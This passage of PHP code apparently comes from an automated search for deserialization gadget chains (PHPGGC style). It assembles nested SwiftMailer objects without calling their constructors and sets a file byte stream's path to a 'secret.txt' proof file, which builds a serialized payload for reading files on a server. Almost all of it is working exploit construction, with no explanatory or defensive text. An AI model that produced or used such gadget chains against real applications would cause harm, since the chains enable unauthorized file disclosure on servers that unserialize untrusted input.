setp($v233, "alternativePartOrder", ["text/plain" => 1, "text/html" => 2, "multipart/related" => 3]);
setp($v233, "id", "5a2864fa6c616bd48953f653f601afeb@swift.generated");
$v310 = (new \ReflectionClass('Swift_Message'))->newInstanceWithoutConstructor();
$v310->__props = ["\x00Swift_Message\x00headerSigners", "\x00Swift_Message\x00bodySigners", "\x00Swift_Message\x00savedMessage", "\x00*\x00userFormat", "\x00*\x00userCharset", "\x00*\x00userDelSp", "\x00Swift_Mime_MimePart\x00nestingLevel", "\x00Swift_Mime_SimpleMimeEntity\x00headers", "\x00Swift_Mime_SimpleMimeEntity\x00body", "\x00Swift_Mime_SimpleMimeEntity\x00encoder", "\x00Swift_Mime_SimpleMimeEntity\x00idGenerator", "\x00Swift_Mime_SimpleMimeEntity\x00boundary", "\x00Swift_Mime_SimpleMimeEntity\x00compositeRanges", "\x00Swift_Mime_SimpleMimeEntity\x00compoundLevelFilters", "\x00Swift_Mime_SimpleMimeEntity\x00cache", "\x00Swift_Mime_SimpleMimeEntity\x00immediateChildren", "\x00Swift_Mime_SimpleMimeEntity\x00children", "\x00Swift_Mime_SimpleMimeEntity\x00maxLineLength", "\x00Swift_Mime_SimpleMimeEntity\x00alternativePartOrder", "\x00Swift_Mime_SimpleMimeEntity\x00id", "\x00Swift_Mime_SimpleMimeEntity\x00cacheKey", "\x00*\x00userContentType", "\x00Swift_Mime_SimpleMimeEntity\x00nestingLevel"];
setp($v310, "headerSigners", []);
setp($v310, "bodySigners", []);
setp($v310, "savedMessage", []);
setp($v310, "userFormat", null);
setp($v310, "userCharset", "utf-8");
setp($v310, "userDelSp", null);
setp($v310, "nestingLevel", 4096);
$v318 = (new \ReflectionClass('Swift_Mime_SimpleHeaderSet'))->newInstanceWithoutConstructor();
$v318->__props = ["\x00Swift_Mime_SimpleHeaderSet\x00factory", "\x00Swift_Mime_SimpleHeaderSet\x00headers", "\x00Swift_Mime_SimpleHeaderSet\x00order", "\x00Swift_Mime_SimpleHeaderSet\x00required", "\x00Swift_Mime_SimpleHeaderSet\x00charset"];
$v319 = (new \ReflectionClass('Swift_Mime_SimpleHeaderFactory'))->newInstanceWithoutConstructor();
$v319->__props = ["\x00Swift_Mime_SimpleHeaderFactory\x00encoder", "\x00Swift_Mime_SimpleHeaderFactory\x00paramEncoder", "\x00Swift_Mime_SimpleHeaderFactory\x00emailValidator", "\x00Swift_Mime_SimpleHeaderFactory\x00charset", "\x00Swift_Mime_SimpleHeaderFactory\x00addressEncoder"];
$v320 = (new \ReflectionClass('Swift_Mime_HeaderEncoder_QpHeaderEncoder'))->newInstanceWithoutConstructor();
$v320->__props = ["\x00*\x00charStream", "\x00*\x00filter"];
$v321 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v321->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v321, "charReader", null);
setp($v321, "charReaderFactory", $v14);
setp($v321, "charset", "utf-8");
setp($v321, "datas", "");
setp($v321, "datasSize", 0);
setp($v321, "map", null);
setp($v321, "mapType", 0);
setp($v321, "charCount", 0);
setp($v321, "currentPos", 0);
setp($v320, "charStream", $v321);
setp($v320, "filter", null);
setp($v319, "encoder", $v320);
$v332 = (new \ReflectionClass('Swift_Encoder_Rfc2231Encoder'))->newInstanceWithoutConstructor();
$v332->__props = ["\x00Swift_Encoder_Rfc2231Encoder\x00charStream"];
$v333 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v333->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v333, "charReader", null);
setp($v333, "charReaderFactory", $v14);
setp($v333, "charset", "utf-8");
setp($v333, "datas", "");
setp($v333, "datasSize", 0);
setp($v333, "map", null);
setp($v333, "mapType", 0);
setp($v333, "charCount", 0);
setp($v333, "currentPos", 0);
setp($v332, "charStream", $v333);
setp($v319, "paramEncoder", $v332);
setp($v319, "emailValidator", $v34);
setp($v319, "charset", "utf-8");
$v345 = (new \ReflectionClass('Swift_AddressEncoder_IdnAddressEncoder'))->newInstanceWithoutConstructor();
$v345->__props = [];
setp($v319, "addressEncoder", $v345);
setp($v318, "factory", $v319);
setp($v318, "headers", []);
setp($v318, "order", []);
setp($v318, "required", []);
setp($v318, "charset", "utf-8");
setp($v310, "headers", $v318);
$v350 = (new \ReflectionClass('Swift_ByteStream_FileByteStream'))->newInstanceWithoutConstructor();
$v350->__props = ["\x00Swift_ByteStream_FileByteStream\x00offset", "\x00Swift_ByteStream_FileByteStream\x00path", "\x00Swift_ByteStream_FileByteStream\x00mode", "\x00Swift_ByteStream_FileByteStream\x00reader", "\x00Swift_ByteStream_FileByteStream\x00writer", "\x00Swift_ByteStream_FileByteStream\x00seekable", "\x00*\x00sequence", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00filters", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00writeBuffer", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00mirrors"];
setp($v350, "offset", 0);
setp($v350, "path", "/data/phpggc-hunt/projects/swiftmailer/exh/proof/fr-fr1-secret.txt");
setp($v350, "mode", "rb");
setp($v350, "reader", null);
setp($v350, "writer", null);
setp($v350, "seekable", null);
setp($v350, "sequence", 0);
setp($v350, "filters", []);
setp($v350, "writeBuffer", "");
setp($v350, "mirrors", []);
setp($v310, "body", $v350);
$v361 = (new \ReflectionClass('Swift_Mime_ContentEncoder_PlainContentEncoder'))->newInstanceWithoutConstructor();
$v361->__props = ["\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00name", "\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00canonical"];
setp($v361, "name", "7bit");
setp($v361, "canonical", true);
setp($v310, "encoder", $v361);
setp($v310, "idGenerator", $v197);
setp($v310, "boundary", null);
setp($v310, "compositeRanges", ["multipart/mixed" => [0 => 16, 1 => 256], "multipart/alternative" => [0 => 256, 1 => 4096], "multipart/related" => [0 => 4096, 1 => 65536]]);
setp($v310, "compoundLevelFilters", [69632 => [4096 => ["text/plain" => 4096, "text/html" => 65536]]]);
$v381 = (new \ReflectionClass('Swift_KeyCache_ArrayKeyCache'))->newInstanceWithoutConstructor();
$v381->__props = ["\x00Swift_KeyCache_ArrayKeyCache\x00contents", "\x00Swift_KeyCache_ArrayKeyCache\x00stream"];
setp($v381, "contents", []);
$v383 = (new \ReflectionClass('Swift_KeyCache_SimpleKeyCacheInputStream'))->newInstanceWithoutConstructor();
$v383->__props = ["\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00keyCache", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00nsKey", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00itemKey", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00writeThrough"];
setp($v383, "keyCache", null);
setp($v383, "nsKey", null);
setp($v383, "itemKey", null);
setp($v383, "writeThrough", null);
setp($v381, "stream", $v383);
setp($v310, "cache", $v381);
setp($v310, "immediateChildren", []);
setp($v310, "children", []);
setp($v310, "maxLineLength", 78);
setp($v310, "alternativePartOrder", ["text/plain" => 1, "text/html" => 2, "multipart/related" => 3]);
setp($v310, "id", "23717221a23f83bd10c758a260d0df25@swift.generated");
setp($v310, "cacheKey", "s");
setp($v310, "userContentType", "text/plain");
setp($v310, "nestingLevel_2", 4096);
setp($v233, "cacheKey", $v310);
setp($v233, "userContentType", "text/plain");
setp($v233, "nestingLevel_2", 4096);
setp($v1, "cacheKey", $v233);
setp($v1, "userContentType", "text/plain");
setp($v1, "nestingLevel_2", 4096);

echo hunt_ws($v1);
}
